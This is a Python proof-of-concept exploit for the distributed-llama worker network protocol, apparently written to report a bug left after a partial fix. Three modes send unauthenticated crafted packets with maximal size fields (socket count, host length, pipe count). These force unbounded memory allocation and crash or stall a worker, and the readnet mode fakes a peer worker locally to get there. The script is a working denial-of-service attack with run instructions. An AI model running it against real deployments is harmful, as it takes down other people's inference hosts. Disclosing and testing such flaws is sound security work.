#!/usr/bin/env python3
"""Minimal PoCs: unauthenticated unbounded allocations in distributed-llama
worker protocol (src/nn/nn-network.cpp), remaining after commit 88e1cf3 which
only fixed the nSockets=0 NULL write (issue #308).

Build:
    make -j8 dllama

Run each stage against a worker started with a memory cap (to model small
devices such as Raspberry Pi; without a cap the allocation still stalls/OOMs):
    (ulimit -v 262144; ./dllama worker --port 9990) &
    python3 poc_worker_unbounded_alloc.py nsockets 127.0.0.1 9990
    python3 poc_worker_unbounded_alloc.py hostlen 127.0.0.1 9990
    python3 poc_worker_unbounded_alloc.py readnet 127.0.0.1 9990
"""
import socket
import struct
import sys
import threading
import time

ACK = 23571114
mode = sys.argv[1] if len(sys.argv) > 1 else "nsockets"
host = sys.argv[2] if len(sys.argv) > 2 else "127.0.0.1"
port = int(sys.argv[3]) if len(sys.argv) > 3 else 9990


def send_nsockets():
    s = socket.create_connection((host, port), timeout=5)
    # nSockets = UINT32_MAX, nodeIndex = 0 passes 88e1cf3's check
    # (nSockets != 0 && nodeIndex < nSockets), then allocates a vector of
    # 4,294,967,295 NnSocket objects plus two equal-sized counter vectors.
    s.sendall(struct.pack("<II", 0xFFFFFFFF, 0))
    s.close()


def send_hostlen():
    s = socket.create_connection((host, port), timeout=5)
    # nSockets = 2, nodeIndex = 0 => nNodes = 1; hostLen is unbounded.
    s.sendall(struct.pack("<III", 2, 0, 0xFFFFFFFF))
    s.close()


def send_readnet():
    # Fake peer worker on a local port so the victim's serve() completes.
    wl = socket.socket()
    wl.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    wl.bind(("127.0.0.1", 0))
    wl.listen(1)
    fake_port = wl.getsockname()[1]

    def fake_worker():
        conn, _ = wl.accept()
        conn.recv(4)  # NnSocket::sendWorkerIndex()
        conn.close()

    threading.Thread(target=fake_worker, daemon=True).start()

    s = socket.create_connection((host, port), timeout=5)
    peer = b"127.0.0.1\0"
    s.sendall(struct.pack("<II", 2, 0) +
              struct.pack("<I", len(peer)) + peer +
              struct.pack("<i", fake_port))
    s.sendall(struct.pack("<I", ACK))  # "root is ready" ack
    time.sleep(0.3)
    s.sendall(struct.pack("<I", ACK))  # readNet() readAck
    s.sendall(struct.pack("<II", 1, 1))  # nBatches, nNodes
    s.sendall(struct.pack("<I", 0xFFFFFFFF))  # nPipes -> new NnPipeConfig[nPipes]()
    time.sleep(0.5)
    s.close()
    wl.close()


{"nsockets": send_nsockets, "hostlen": send_hostlen, "readnet": send_readnet}[mode]()
print("sent", mode, "to", host, port)
